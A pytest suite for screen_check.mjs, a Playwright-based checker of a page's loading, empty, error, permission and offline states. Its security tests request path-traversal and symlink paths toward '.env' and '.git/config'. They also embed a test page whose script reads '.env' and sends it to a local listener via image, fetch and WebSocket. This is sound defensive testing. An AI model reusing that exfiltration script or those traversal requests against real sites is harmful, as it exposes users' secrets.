"""screen_check.mjs. The first group needs Node only. The browser tests need Playwright: set PLAYWRIGHT_DIR to a folder that has it."""
import json
import os
import pathlib
import shutil
import subprocess
import tempfile

SKILL = pathlib.Path(__file__).resolve().parents[1] / "skills" / "app-frontend-engineer-agent"
SCRIPT = SKILL / "scripts" / "screen_check.mjs"
SAMPLE = SKILL / "scripts" / "sample"


def node(code):
    r = subprocess.run(["node", "--input-type=module", "-e", f"import * as p from {json.dumps(SCRIPT.as_uri())};\n{code}"], capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    return json.loads(r.stdout)


def cli(*args, cwd=None):
    r = subprocess.run(["node", str(SCRIPT), *map(str, args)], capture_output=True, text=True, cwd=cwd, timeout=300)
    assert "at async" not in r.stderr, r.stderr
    return r.returncode, r.stdout + r.stderr


def test_bad_input_is_one_line_and_exit_2():
    page = SAMPLE / "members.html"
    with tempfile.TemporaryDirectory() as tmp:
        bad = pathlib.Path(tmp, "bad.json")
        bad.write_text("")
        for args in ([], [page], ["nowhere.html", "--api", "**/x"], [page, "--api"], [page, page, "--api", "x"], [page, "--api", "x", "--mock", bad],
                     [page, "--api", "x", "--mock", "nowhere.json"], [page, "--api", "x", "--widths", "phone"], [tmp, "--api", "x"]):
            code, out = cli(*args)
            assert code == 2 and out.startswith("error: ") and len(out.strip().splitlines()) == 1, (args, out)


def test_no_playwright_is_said_and_never_a_pass():
    with tempfile.TemporaryDirectory() as tmp:
        shutil.copy(SCRIPT, tmp)
        r = subprocess.run(["node", "screen_check.mjs", str(SAMPLE / "members.html"), "--api", "**/api/members"], capture_output=True, text=True, cwd=tmp)
        assert r.returncode == 2 and "No state was tested" in r.stderr and os.listdir(tmp) == ["screen_check.mjs"]


def test_emptied_keeps_the_shape():
    data = {"total": 1234, "page": 2, "note": 'a, "b"', "rows": [1], "meta": {"count": 9, "items": [{"a": 1}], "day": "2026-12-31"}, "x": None}
    got = node(f"console.log(JSON.stringify([p.emptied({json.dumps(data)}), p.emptied([1,2])]))")
    assert got == [{"total": 0, "page": 2, "note": 'a, "b"', "rows": [], "meta": {"count": 0, "items": [], "day": "2026-12-31"}, "x": None}, []]


def look(text="", **k):
    return {"text": text, "busy": False, "buttons": [], "errors": [], "shift": 0, "during": "", **k}


def judge(**s):
    s = {k.replace("_", " "): v for k, v in s.items()}
    return node(f"console.log(JSON.stringify(p.judge({json.dumps(s)})))")


def test_a_screen_that_talks_is_quiet_and_one_that_does_not_is_found():
    data = look("Team\nAna")
    good = judge(data=data, slow=look("Team\nAna", during="Team\nLoading"), empty=look("Team\nOnly you so far"), broken=look("Team\nDid not load", buttons=["Try again"]),
                 not_allowed=look("Team\nAsk the owner"), offline=look("Team\nAna\nYou are offline"))
    assert good == [], good
    bad = judge(data=data, slow=look("Team\nAna", during="Team", shift=0.4), empty=look("Team"), broken=look("Team\nE_RAW_4711 select"), not_allowed=look("Team", busy=True),
                offline=look("Team\nAna", errors=["x is not a function"]))
    kinds = [s for s, _ in bad]
    assert kinds == ["slow", "slow", "empty", "broken", "broken", "not allowed", "offline", "offline"], bad
    same = judge(data=data, slow=look(during="Team\nWait"), broken=look("Team\nOops", buttons=["Again"]), not_allowed=look("Team\nOops"))
    assert ["not allowed", "says the same as a failure. The user cannot know whom to ask"] in same


def browser_dir():
    d = os.environ.get("PLAYWRIGHT_DIR") or str(SKILL.parents[1])
    ok = subprocess.run(["node", "-e", "require.resolve('playwright')"], cwd=d, capture_output=True).returncode == 0
    if not ok:
        print("SKIPPED a browser test: no Playwright. Set PLAYWRIGHT_DIR to a folder that has it.")
    return d if ok else None


def test_browser_first_version_and_fixed_version():
    d = browser_dir()
    if not d:
        return
    with tempfile.TemporaryDirectory() as tmp:
        flags = ["--api", "**/api/members", "--mock", SAMPLE / "members.json", "--widths", "390"]
        code, out = cli(SAMPLE / "members.html", *flags, "--out", tmp + "/a", cwd=d)
        assert code == 1 and "7 of 7 looks done, 8 findings" in out, out
        assert "empty, not allowed at 390 px | says nothing" in out and "scrolls sideways" in out and "own error text" in out
        code, out = cli(SAMPLE / "members-fixed.html", *flags, "--out", tmp + "/b", cwd=d)
        assert code == 0 and "7 of 7 looks done, 0 findings" in out, out


def test_browser_a_pattern_that_matches_nothing_is_no_pass():
    d = browser_dir()
    if not d:
        return
    with tempfile.TemporaryDirectory() as tmp:
        code, out = cli(SAMPLE / "members.html", "--api", "**/api/people", "--mock", SAMPLE / "members.json", "--out", tmp + "/a", cwd=d)
        assert code == 2 and "no request matched" in out and "/api/members" in out, out


# Independent review of 2026-12-31.
def test_a_local_page_gets_only_open_files_of_its_folder():
    with tempfile.TemporaryDirectory() as tmp:
        d = pathlib.Path(tmp, "site")
        (d / ".git").mkdir(parents=True)
        (d / "a b").mkdir()
        for f in ("page.html", "a b/x.css", ".env", ".git/config", "../outside.txt"):
            (d / f).write_text("x")
        (d / "link.txt").symlink_to(d / ".." / "outside.txt")
        (d / "env.txt").symlink_to(".env")
        (d / "same.css").symlink_to("a b/x.css")
        asked = ["/page.html", "/a%20b/x.css", "/same.css", "/.env", "/.git/config", "/%2e%2e/outside.txt", "/..%2foutside.txt", "/link.txt", "/env.txt", "/nowhere", "/a%20b", "/%E0", "/"]
        got = node(f"console.log(JSON.stringify({json.dumps(asked)}.map((x) => p.localFile({json.dumps(str(d))}, x) !== '')))")
        assert got == [True] * 3 + [False] * 10, list(zip(asked, got))


def test_text_of_the_page_is_printed_without_control_codes():
    got = node(r"""console.log(JSON.stringify([p.plain('Sa\x1b[2Jve\u202e  now\n\u200bx'), p.plain('a'.repeat(999)).length, p.plain('Caf\u00e9 \u65e5\u672c')]))""")
    assert got == ["Sa[2Jve now x", 300, "Caf\u00e9 \u65e5\u672c"], got


def test_browser_a_local_page_cannot_read_hidden_files_or_reach_another_host():
    import http.server
    import threading
    d = browser_dir()
    if not d:
        return
    came = []

    class Server(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            came.append(self.path)
            self.send_response(200)
            self.end_headers()

        def log_message(self, *a):
            pass
    server = http.server.HTTPServer(("127.0.0.1", 0), Server)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    host = f"127.0.0.1:{server.server_port}"
    with tempfile.TemporaryDirectory() as tmp:
        site = pathlib.Path(tmp, "site")
        site.mkdir()
        (site / ".env").write_text("KEY=topsecret")
        (site / "open.txt").write_text("open file")
        (site / "my page.html").write_text(f"""<!doctype html><title>x</title><button style="width:10px;height:10px">Sa\x1b[2Jve</button><p id=o></p><script>
          const get = (u) => fetch(u).then((r) => r.ok ? r.text() : 'no').catch(() => 'no');
          (async () => {{ await fetch('/api/members'); const t = [await get('/.env'), await get('/open.txt')].join();
            o.textContent = t.includes('topsecret') ? 'LEAK' : t; new Image().src = 'http://{host}/i?' + t; get('http://{host}/f?' + t); new WebSocket('ws://{host}/w'); }})();</script>""")
        code, out = cli(site / "my page.html", "--api", "**/api/members", "--mock", SAMPLE / "members.json", "--widths", "390", "--out", tmp + "/a", cwd=d)
        assert code == 1 and "7 of 7 looks done" in out and "\x1b" not in out and "Sa[2Jve" in out, out
        assert came == [] and "Not loaded" in out and host in out, (came, out)
        code, out = cli(site / "my page.html", "--api", "**/api/members", "--widths", "390", "--out", tmp + "/b", cwd=d)
        assert code == 2 and came == [] and "needs --mock" in out, (code, came, out)
    server.shutdown()
